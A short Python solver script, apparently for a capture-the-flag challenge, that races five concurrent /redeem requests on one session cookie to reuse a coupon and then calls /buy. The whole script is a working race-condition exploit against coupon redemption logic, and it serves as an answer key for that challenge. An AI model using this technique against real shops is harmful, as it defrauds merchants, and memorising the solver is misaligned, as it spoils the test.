"""free-coupon solver: race /redeem with one sid, then /buy.

Usage: python3 -I free-coupon-solve.py http://HOST:PORT
"""
import sys
import threading
import urllib.request

base = sys.argv[1].rstrip("/")

with urllib.request.urlopen(base + "/") as r:
    cookie = r.headers["Set-Cookie"].split(";")[0]


def get(path):
    req = urllib.request.Request(base + path, headers={"Cookie": cookie})
    with urllib.request.urlopen(req, timeout=30) as r:
        return r.read().decode()


threads = [threading.Thread(target=get, args=("/redeem",)) for _ in range(5)]
for t in threads:
    t.start()
for t in threads:
    t.join()

print(get("/"))
print(get("/buy"))
